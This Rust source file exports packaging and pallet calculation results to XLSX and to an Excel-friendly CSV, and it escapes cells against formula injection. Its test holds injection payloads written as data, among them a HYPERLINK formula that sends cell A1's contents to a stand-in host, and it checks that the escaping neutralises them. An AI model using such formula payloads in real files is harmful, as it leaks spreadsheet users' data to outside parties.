//! Results to `.xlsx` (formatted, one row per article + KPI columns) and to an Excel-friendly
//! CSV (semicolon separated, comma decimals, UTF-8 with BOM).

use crate::num::round;
use rust_xlsxwriter::{
    ConditionalFormat3ColorScale, ConditionalFormatDataBar, Format, FormatAlign, FormatBorder,
    Workbook, Worksheet, XlsxError,
};
use sb_core::{SolveRequest, SolveResponse};
use std::collections::BTreeSet;

/// One article: the request and its result.
#[derive(Debug, Clone, Copy)]
pub struct ResultRow<'a> {
    /// Source row in the imported sheet (1-based), if any.
    pub row: Option<usize>,
    pub request: &'a SolveRequest,
    pub response: &'a SolveResponse,
}

#[derive(Debug, Clone, PartialEq)]
enum Val {
    Empty,
    Text(String),
    /// value, decimals
    Num(f64, usize),
}

#[derive(Clone, Copy)]
enum Kind {
    Text,
    Int,
    Dec1,
    Dec2,
    Money,
}

struct Col {
    header: &'static str,
    width: f64,
    kind: Kind,
    get: fn(&ResultRow) -> Val,
}

fn num(v: f64, d: usize) -> Val {
    if v.is_finite() {
        Val::Num(round(v, d as i32), d)
    } else {
        Val::Empty
    }
}
fn opt_num<T: Into<f64>>(v: Option<T>, d: usize) -> Val {
    v.map(|x| num(x.into(), d)).unwrap_or(Val::Empty)
}
fn text<S: Into<String>>(s: S) -> Val {
    let s = s.into();
    if s.is_empty() {
        Val::Empty
    } else {
        Val::Text(s)
    }
}
fn best<'a>(r: &ResultRow<'a>) -> Option<&'a sb_core::PalletSolution> {
    r.response.pallets.first()
}
fn u64f(v: Option<u64>) -> Option<f64> {
    v.map(|x| x as f64)
}

fn columns() -> Vec<Col> {
    vec![
        Col {
            header: "Rij",
            width: 6.0,
            kind: Kind::Int,
            get: |r| opt_num(r.row.map(|x| x as f64), 0),
        },
        Col {
            header: "Artikelnummer",
            width: 16.0,
            kind: Kind::Text,
            get: |r| text(r.request.product.sku.clone().unwrap_or_default()),
        },
        Col {
            header: "Naam",
            width: 28.0,
            kind: Kind::Text,
            get: |r| text(r.request.product.name.clone()),
        },
        Col {
            header: "Klant",
            width: 12.0,
            kind: Kind::Text,
            get: |r| {
                text(
                    r.request
                        .customer
                        .clone()
                        .or_else(|| r.response.resolved.customer.clone())
                        .unwrap_or_default(),
                )
            },
        },
        Col {
            header: "Lengte (mm)",
            width: 10.0,
            kind: Kind::Dec1,
            get: |r| num(r.request.product.dims.length, 1),
        },
        Col {
            header: "Breedte (mm)",
            width: 10.0,
            kind: Kind::Dec1,
            get: |r| num(r.request.product.dims.width, 1),
        },
        Col {
            header: "Hoogte (mm)",
            width: 10.0,
            kind: Kind::Dec1,
            get: |r| num(r.request.product.dims.height, 1),
        },
        Col {
            header: "Gewicht (kg)",
            width: 10.0,
            kind: Kind::Dec2,
            get: |r| opt_num(r.request.product.weight, 3),
        },
        Col {
            header: "Aantal",
            width: 9.0,
            kind: Kind::Int,
            get: |r| opt_num(u64f(r.request.quantity), 0),
        },
        Col {
            header: "Status",
            width: 8.0,
            kind: Kind::Text,
            get: |r| {
                text(if r.response.ok && !r.response.pallets.is_empty() {
                    "OK"
                } else {
                    "Fout"
                })
            },
        },
        Col {
            header: "Omdoos (mm)",
            width: 16.0,
            kind: Kind::Text,
            get: |r| match r.response.chain.last() {
                Some(l) if r.response.chain.len() > 1 => text(format!(
                    "{:.0} x {:.0} x {:.0}",
                    l.dims.length, l.dims.width, l.dims.height
                )),
                _ => Val::Empty,
            },
        },
        Col {
            header: "St/doos",
            width: 8.0,
            kind: Kind::Int,
            get: |r| {
                if r.response.ok {
                    num(r.response.totals.units_per_case as f64, 0)
                } else {
                    Val::Empty
                }
            },
        },
        Col {
            header: "Dozen/pallet",
            width: 10.0,
            kind: Kind::Int,
            get: |r| opt_num(best(r).map(|p| p.count as f64), 0),
        },
        Col {
            header: "St/pallet",
            width: 10.0,
            kind: Kind::Int,
            get: |r| opt_num(best(r).map(|p| p.units as f64), 0),
        },
        Col {
            header: "TiHi",
            width: 16.0,
            kind: Kind::Text,
            get: |r| text(best(r).map(|p| p.ti_hi.clone()).unwrap_or_default()),
        },
        Col {
            header: "Lagen",
            width: 7.0,
            kind: Kind::Int,
            get: |r| opt_num(best(r).map(|p| p.layers as f64), 0),
        },
        Col {
            header: "Hoogte pallet (mm)",
            width: 12.0,
            kind: Kind::Int,
            get: |r| opt_num(best(r).map(|p| p.total_height), 0),
        },
        Col {
            header: "Gewicht pallet (kg)",
            width: 12.0,
            kind: Kind::Dec1,
            get: |r| opt_num(best(r).map(|p| p.total_weight), 1),
        },
        Col {
            header: "Lucht %",
            width: 9.0,
            kind: Kind::Dec1,
            get: |r| opt_num(best(r).map(|p| p.air_pct), 1),
        },
        Col {
            header: "Volume-eff. %",
            width: 11.0,
            kind: Kind::Dec1,
            get: |r| opt_num(best(r).map(|p| p.volume_eff_pct), 1),
        },
        Col {
            header: "Stabiliteit %",
            width: 11.0,
            kind: Kind::Dec1,
            get: |r| opt_num(best(r).map(|p| p.stability_pct), 1),
        },
        Col {
            header: "Pallets nodig",
            width: 10.0,
            kind: Kind::Int,
            get: |r| opt_num(u64f(r.response.totals.pallets_needed), 0),
        },
        Col {
            header: "Pallets/container",
            width: 12.0,
            kind: Kind::Int,
            get: |r| opt_num(r.response.totals.pallets_per_container.map(|x| x as f64), 0),
        },
        Col {
            header: "St/container (pallets)",
            width: 14.0,
            kind: Kind::Int,
            get: |r| opt_num(u64f(r.response.totals.units_per_container_pallets), 0),
        },
        Col {
            header: "St/container (los)",
            width: 13.0,
            kind: Kind::Int,
            get: |r| opt_num(u64f(r.response.totals.units_per_container_loose), 0),
        },
        Col {
            header: "Containers nodig",
            width: 11.0,
            kind: Kind::Int,
            get: |r| opt_num(u64f(r.response.totals.containers_needed), 0),
        },
        Col {
            header: "Lucht verscheept %",
            width: 12.0,
            kind: Kind::Dec1,
            get: |r| {
                if r.response.ok {
                    num(r.response.totals.air_shipped_pct, 1)
                } else {
                    Val::Empty
                }
            },
        },
        Col {
            header: "Vracht/st (EUR)",
            width: 11.0,
            kind: Kind::Money,
            get: |r| opt_num(r.response.totals.freight_per_unit, 3),
        },
        Col {
            header: "Karton m2/st",
            width: 10.0,
            kind: Kind::Dec2,
            get: |r| opt_num(r.response.totals.board_m2_per_unit, 3),
        },
        Col {
            header: "CO2 g/st",
            width: 9.0,
            kind: Kind::Dec1,
            get: |r| opt_num(r.response.totals.co2_g_per_unit, 1),
        },
        Col {
            header: "Beste maatwijziging",
            width: 48.0,
            kind: Kind::Text,
            get: |r| {
                text(
                    r.response
                        .suggestions
                        .first()
                        .map(|s| s.text.clone())
                        .unwrap_or_default(),
                )
            },
        },
        Col {
            header: "Winst %",
            width: 8.0,
            kind: Kind::Dec1,
            get: |r| opt_num(r.response.suggestions.first().map(|s| s.gain_pct), 1),
        },
        Col {
            header: "Meldingen",
            width: 50.0,
            kind: Kind::Text,
            get: |r| {
                text(
                    r.response
                        .messages
                        .iter()
                        .filter(|m| m.level != "info")
                        .map(|m| m.text.clone())
                        .collect::<Vec<_>>()
                        .join("; "),
                )
            },
        },
    ]
}

fn extra_keys(rows: &[ResultRow]) -> Vec<String> {
    let mut seen = BTreeSet::new();
    let mut out = Vec::new();
    for r in rows {
        for k in r.request.product.extra.keys() {
            if seen.insert(k.clone()) {
                out.push(k.clone());
            }
        }
    }
    out
}

fn extra_val(r: &ResultRow, k: &str) -> Val {
    match r.request.product.extra.get(k) {
        None | Some(serde_json::Value::Null) => Val::Empty,
        Some(serde_json::Value::Number(n)) => {
            n.as_f64().map(|v| Val::Num(v, 6)).unwrap_or(Val::Empty)
        }
        Some(serde_json::Value::String(s)) => text(s.clone()),
        Some(v) => text(v.to_string()),
    }
}

fn csv_field(s: &str) -> String {
    if s.contains(';') || s.contains('"') || s.contains('\n') || s.contains('\r') {
        format!("\"{}\"", s.replace('"', "\"\""))
    } else {
        s.to_string()
    }
}

/// A text cell for the CSV. Text that Excel would read as a formula (`=`, `+`, `-`, `@`, or a
/// leading tab / carriage return) gets a leading `'` so it stays inert text: names, SKUs and
/// extra columns come from customer files and CRM requests. Numbers are not text cells.
fn csv_text(s: &str) -> String {
    let risky = s.starts_with(['\t', '\r'])
        || s.trim_start()
            .starts_with(['=', '+', '-', '@', '\u{FF1D}', '\u{FF0B}', '\u{FF0D}']);
    if risky {
        csv_field(&format!("'{s}"))
    } else {
        csv_field(s)
    }
}

fn csv_num(v: f64, d: usize) -> String {
    let s = format!("{:.*}", d, v);
    let s = if s.contains('.') {
        s.trim_end_matches('0').trim_end_matches('.').to_string()
    } else {
        s
    };
    s.replace('.', ",")
}

/// Excel-friendly CSV: `;` separated, comma decimals, UTF-8 with BOM, CRLF line ends.
pub fn to_csv(rows: &[ResultRow]) -> String {
    let cols = columns();
    let extras = extra_keys(rows);
    let mut out = String::from("\u{feff}");
    let headers: Vec<String> = cols
        .iter()
        .map(|c| csv_field(c.header))
        .chain(extras.iter().map(|e| csv_text(e)))
        .collect();
    out.push_str(&headers.join(";"));
    out.push_str("\r\n");
    for r in rows {
        let vals: Vec<Val> = cols
            .iter()
            .map(|c| (c.get)(r))
            .chain(extras.iter().map(|k| extra_val(r, k)))
            .collect();
        let cells: Vec<String> = vals
            .iter()
            .map(|v| match v {
                Val::Empty => String::new(),
                Val::Text(t) => csv_text(t),
                Val::Num(n, d) => csv_num(*n, *d),
            })
            .collect();
        out.push_str(&cells.join(";"));
        out.push_str("\r\n");
    }
    out
}

/// A formatted workbook: sheet "Resultaten" (frozen header, filters, data bars) and sheet "Info".
pub fn to_xlsx(rows: &[ResultRow]) -> anyhow::Result<Vec<u8>> {
    Ok(build_xlsx(rows)?)
}

fn build_xlsx(rows: &[ResultRow]) -> Result<Vec<u8>, XlsxError> {
    let mut wb = Workbook::new();
    let cols = columns();
    let extras = extra_keys(rows);
    let navy = "#1E293B";
    let head = Format::new()
        .set_bold()
        .set_font_color("#FFFFFF")
        .set_background_color(navy)
        .set_text_wrap()
        .set_align(FormatAlign::Center)
        .set_align(FormatAlign::VerticalCenter)
        .set_border(FormatBorder::Thin)
        .set_border_color("#334155");
    let base = Format::new()
        .set_border(FormatBorder::Thin)
        .set_border_color("#E2E8F0");
    let f_text = base.clone();
    let f_int = base.clone().set_num_format("#,##0");
    let f_d1 = base.clone().set_num_format("#,##0.0");
    let f_d2 = base.clone().set_num_format("#,##0.00");
    let f_money = base.clone().set_num_format("€ #,##0.000");
    let f_gen = base.clone().set_num_format("General");
    let f_err = base.clone().set_font_color("#B91C1C").set_bold();
    let f_ok = base.clone().set_font_color("#15803D").set_bold();

    {
        let ws: &mut Worksheet = wb.add_worksheet();
        ws.set_name("Resultaten")?;
        ws.set_row_height(0, 36)?;
        let mut c = 0u16;
        for col in &cols {
            ws.write_string_with_format(0, c, col.header, &head)?;
            ws.set_column_width(c, col.width)?;
            c += 1;
        }
        for e in &extras {
            ws.write_string_with_format(0, c, e.as_str(), &head)?;
            ws.set_column_width(c, (e.chars().count() as f64 + 2.0).clamp(8.0, 30.0))?;
            c += 1;
        }
        let ncols = c;
        for (i, r) in rows.iter().enumerate() {
            let row = (i + 1) as u32;
            let mut c = 0u16;
            for col in &cols {
                let v = (col.get)(r);
                let fmt = match (col.header, &v) {
                    ("Status", Val::Text(t)) if t == "OK" => &f_ok,
                    ("Status", _) => &f_err,
                    _ => match col.kind {
                        Kind::Text => &f_text,
                        Kind::Int => &f_int,
                        Kind::Dec1 => &f_d1,
                        Kind::Dec2 => &f_d2,
                        Kind::Money => &f_money,
                    },
                };
                write_val(ws, row, c, &v, fmt)?;
                c += 1;
            }
            for k in &extras {
                write_val(ws, row, c, &extra_val(r, k), &f_gen)?;
                c += 1;
            }
        }
        let last = rows.len() as u32;
        ws.set_freeze_panes(1, 3)?;
        ws.autofilter(0, 0, last.max(1), ncols.saturating_sub(1))?;
        if last > 0 {
            let find = |h: &str| cols.iter().position(|c| c.header == h).map(|p| p as u16);
            if let Some(ci) = find("Lucht %") {
                ws.add_conditional_format(
                    1,
                    ci,
                    last,
                    ci,
                    &ConditionalFormatDataBar::new().set_fill_color("#F87171"),
                )?;
            }
            if let Some(ci) = find("Volume-eff. %") {
                let scale = ConditionalFormat3ColorScale::new()
                    .set_minimum_color("#FCA5A5")
                    .set_midpoint_color("#FDE68A")
                    .set_maximum_color("#86EFAC");
                ws.add_conditional_format(1, ci, last, ci, &scale)?;
            }
            if let Some(ci) = find("Winst %") {
                ws.add_conditional_format(
                    1,
                    ci,
                    last,
                    ci,
                    &ConditionalFormatDataBar::new().set_fill_color("#34D399"),
                )?;
            }
        }
    }
    {
        let ws = wb.add_worksheet();
        ws.set_name("Info")?;
        let bold = Format::new().set_bold();
        ws.set_column_width(0, 28)?;
        ws.set_column_width(1, 70)?;
        let ok = rows.iter().filter(|r| r.response.ok).count();
        let info: Vec<(&str, String)> = vec![
            ("Gemaakt met", sb_core::ENGINE.to_string()),
            (
                "Datum",
                chrono::Local::now().format("%Y-%m-%d %H:%M").to_string(),
            ),
            ("Artikelen", rows.len().to_string()),
            ("Berekend", ok.to_string()),
            (
                "Eenheden",
                "maten in mm, gewichten in kg; hoogte pallet is inclusief pallet".to_string(),
            ),
            (
                "Lucht %",
                "100 - productvolume / (palletvlak x toegestane hoogte)".to_string(),
            ),
            (
                "Lucht verscheept %",
                "deel van de vervoerde ruimte dat geen product is".to_string(),
            ),
        ];
        for (i, (k, v)) in info.iter().enumerate() {
            ws.write_string_with_format(i as u32, 0, *k, &bold)?;
            ws.write_string(i as u32, 1, v.as_str())?;
        }
    }
    wb.save_to_buffer()
}

fn write_val(
    ws: &mut Worksheet,
    row: u32,
    col: u16,
    v: &Val,
    fmt: &Format,
) -> Result<(), XlsxError> {
    match v {
        Val::Empty => {
            ws.write_blank(row, col, fmt)?;
        }
        Val::Text(t) => {
            ws.write_string_with_format(row, col, t.as_str(), fmt)?;
        }
        Val::Num(n, _) => {
            ws.write_number_with_format(row, col, *n, fmt)?;
        }
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn csv_and_xlsx() {
        let (req, resp) = crate::sample::sample_pair();
        let mut req2 = req.clone();
        req2.product
            .extra
            .insert("Leverancier".into(), serde_json::json!("Ruby; Toys"));
        let rows = vec![
            ResultRow {
                row: Some(2),
                request: &req,
                response: &resp,
            },
            ResultRow {
                row: Some(3),
                request: &req2,
                response: &resp,
            },
        ];
        let csv = to_csv(&rows);
        assert!(csv.starts_with('\u{feff}'));
        let mut lines = csv.lines();
        let header = lines.next().unwrap();
        assert!(header.contains("Artikelnummer;Naam"));
        assert!(header.ends_with("Leverancier"));
        let l1 = lines.next().unwrap();
        assert!(l1.contains(";385;285;230;6,4;"), "{l1}");
        let l2 = lines.next().unwrap();
        assert!(l2.ends_with("\"Ruby; Toys\""));
        let x = to_xlsx(&rows).unwrap();
        assert!(x.starts_with(b"PK"));
        // the xlsx can be read back by our own importer
        let back = crate::import::import_bytes(&x, "r.xlsx", &Default::default()).unwrap();
        assert_eq!(back.requests.len(), 2);
        assert_eq!(back.requests[0].product.dims, req.product.dims);
    }

    #[test]
    fn csv_text_cannot_become_a_formula() {
        let (mut req, resp) = crate::sample::sample_pair();
        req.product.name = "=HYPERLINK(\"http://x.example/?\"&A1,\"klik\")".into();
        req.product.sku = Some("@SUM(1+1)".into());
        req.product
            .extra
            .insert("+cmd".into(), serde_json::json!("-2+3"));
        req.product
            .extra
            .insert("Getal".into(), serde_json::json!(-5));
        let csv = to_csv(&[ResultRow {
            row: None,
            request: &req,
            response: &resp,
        }]);
        let mut lines = csv.lines();
        let header = lines.next().unwrap();
        assert!(header.contains(";'+cmd"), "{header}");
        let row = lines.next().unwrap();
        assert!(row.contains(";'@SUM(1+1);"), "{row}");
        assert!(row.contains("\"'=HYPERLINK("), "{row}");
        assert!(row.contains(";'-2+3"), "{row}");
        // numbers stay numbers
        assert!(row.ends_with(";-5") || row.contains(";-5;"), "{row}");
        for cell in row.split(';') {
            let c = cell.trim_start_matches('"');
            assert!(!c.starts_with(['=', '+', '@']), "{cell}");
        }
    }
}
